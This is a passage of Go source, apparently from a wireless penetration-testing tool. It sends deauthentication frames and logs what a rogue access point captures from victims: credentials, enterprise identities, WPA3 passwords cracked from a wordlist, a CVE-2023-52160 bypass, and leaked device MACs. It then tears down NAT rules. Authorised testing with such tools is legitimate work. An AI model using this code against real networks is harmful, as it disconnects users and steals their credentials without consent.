		if err, frame := packets.NewDot11DeauthReason(client, apBSSID, apBSSID, uint16(i), reason); err == nil {
			mod.rawTransport.Send(frame)
		}
		// from the client to the AP
		if err, frame := packets.NewDot11DeauthReason(apBSSID, client, apBSSID, uint16(i), reason); err == nil {
			mod.rawTransport.Send(frame)
		}
	}
	return nil
}

func (mod *WiFiModule) rogueOnLease(client net.HardwareAddr, ip net.IP) {
	bssid := ""
	if mod.rogue.ap != nil {
		bssid = mod.rogue.ap.BSSID().String()
	}
	ev := RogueLeaseEvent{
		Client: client.String(),
		IP:     ip.String(),
		AP:     bssid,
	}
	mod.Session.Events.Add("wifi.rogue.client.ip", ev)
	mod.rogue.addLease(ev)
}

func (mod *WiFiModule) rogueOnCred(cred rogue.CredEvent) {
	ev := RogueCredEvent(cred)
	mod.Session.Events.Add("wifi.rogue.cred", ev)
	mod.rogue.addCredential(ev)
}

func (mod *WiFiModule) rogueOnIdentity(client net.HardwareAddr, identity string, inner bool) {
	ssid := ""
	if mod.rogue.ap != nil {
		ssid = mod.rogue.ap.SSIDFor(client)
	}
	ev := RogueIdentityEvent{
		Client:   client.String(),
		Identity: identity,
		Inner:    inner,
		SSID:     ssid,
	}
	mod.Session.Events.Add("wifi.rogue.enterprise.identity", ev)
	mod.rogue.addIdentity(ev)
}

func (mod *WiFiModule) rogueOnBypass(client net.HardwareAddr, ssid string) {
	mod.Info("rogue: %s accepted the enterprise TLV bypass (CVE-2023-52160), giving it a working connection", client)
	ev := RogueBypassEvent{
		Client: client.String(),
		SSID:   ssid,
	}
	mod.Session.Events.Add("wifi.rogue.enterprise.bypass", ev)
	mod.rogue.addBypass(ev)
}

// rogueOnWPA3 reports a successful SAE exchange: the client proved knowledge
// of the password, which came from our wordlist (or the configured one).
func (mod *WiFiModule) rogueOnWPA3(client net.HardwareAddr, password string) {
	mod.Info("rogue: %s completed SAE with password '%s'", client, password)
	ev := RogueWPA3Event{
		Client:   client.String(),
		Password: password,
	}
	mod.Session.Events.Add("wifi.rogue.wpa3.success", ev)
	mod.rogue.addWPA3(ev)
}

// rogueOnPasspointQuery reports a pre-association GAS/ANQP query: the client
// leaked its global (non-randomized) MAC and the info IDs reveal what kind of
// Passpoint credentials it holds.
func (mod *WiFiModule) rogueOnPasspointQuery(client net.HardwareAddr, infoIDs []uint16) {
	ev := RoguePasspointEvent{
		Client:  client.String(),
		InfoIDs: append([]uint16(nil), infoIDs...),
	}
	mod.Session.Events.Add("wifi.rogue.passpoint.query", ev)
	mod.rogue.addPasspoint(ev)
}

func (mod *WiFiModule) stopRogue() error {
	if !mod.rogue.running.Load() {
		return errNotRunning
	}

	mod.Info("stopping rogue AP ...")
	mod.rogueCleanup()
	_ = mod.SetRunning(false, nil)
	return nil
}

// rogueCleanup releases everything startRogue acquired, exactly once (CAS),
// whether called by stopRogue or by the deferred rollback of a failed start;
// safe on partially initialized state.
func (mod *WiFiModule) rogueCleanup() {
	if !mod.rogue.running.CompareAndSwap(true, false) {
		return
	}
	mod.rogue.mu.RLock()
	ap := mod.rogue.ap
	mod.rogue.mu.RUnlock()
	if ap != nil {
		ap.Stop()
		mod.rogue.setAP(nil)
	}
	mod.rogue.clearActive()
	if mod.rogue.keeper != nil {
		mod.rogue.keeper.Close()
		mod.rogue.keeper = nil
	}
	if mod.rogue.tap != nil {
		mod.rogue.tap.Close()
		mod.execLog("ip", "link", "del", rogueTapName)
		mod.rogue.tap = nil
	}
	if mod.rogue.nat {
		if mod.rogue.upstream != "" {
			up := mod.rogue.upstream
			mod.execLog("iptables", "-t", "nat", "-D", "POSTROUTING", "-s", mod.rogueSubnet, "-o", up, "-j", "MASQUERADE")
			mod.execLog("iptables", "-D", "FORWARD", "-s", mod.rogueSubnet, "-o", up, "-j", "ACCEPT")
			mod.execLog("iptables", "-D", "FORWARD", "-d", mod.rogueSubnet, "-i", up, "-m", "conntrack", "--ctstate", "ESTABLISHED,RELATED", "-j", "ACCEPT")
			mod.rogue.upstream = ""
		} else {
			mod.execLog("iptables", "-t", "nat", "-D", "POSTROUTING", "-s", mod.rogueSubnet, "-j", "MASQUERADE")
			mod.execLog("iptables", "-D", "FORWARD", "-s", mod.rogueSubnet, "-j", "ACCEPT")
			mod.execLog("iptables", "-D", "FORWARD", "-d", mod.rogueSubnet, "-m", "conntrack", "--ctstate", "ESTABLISHED,RELATED", "-j", "ACCEPT")
		}
		mod.rogue.nat = false
	}
	if mod.ibssShadow {
		mod.teardownIBSSShadow()
		mod.ibssShadow = false
	}
	if mod.apShadow {
		mod.teardownAPShadow()
		mod.apShadow = false
	}
	mod.closeCaptureLocked()
	if mod.activeMon {
		mod.teardownActiveMonitor()
		mod.activeMon = false
		// restore the interface the vif replaced: the env parameter and the
		// resolved endpoint would otherwise point at the deleted interface
		if mod.rogue.origIfaceName != "" {
			mod.Session.Env.Set("wifi.interface", mod.rogue.origIfaceName)
			mod.rogue.origIfaceName = ""
		}
		if mod.rogue.origIface != nil {
			mod.iface = mod.rogue.origIface
			mod.rogue.origIface = nil
		}
	}
	if mod.iface != nil && !network.IsUserlandSpec(mod.iface.Name()) {
		mod.remanageNetworkManager(mod.iface.Name())
	}
	mod.rawTransport = nil
}
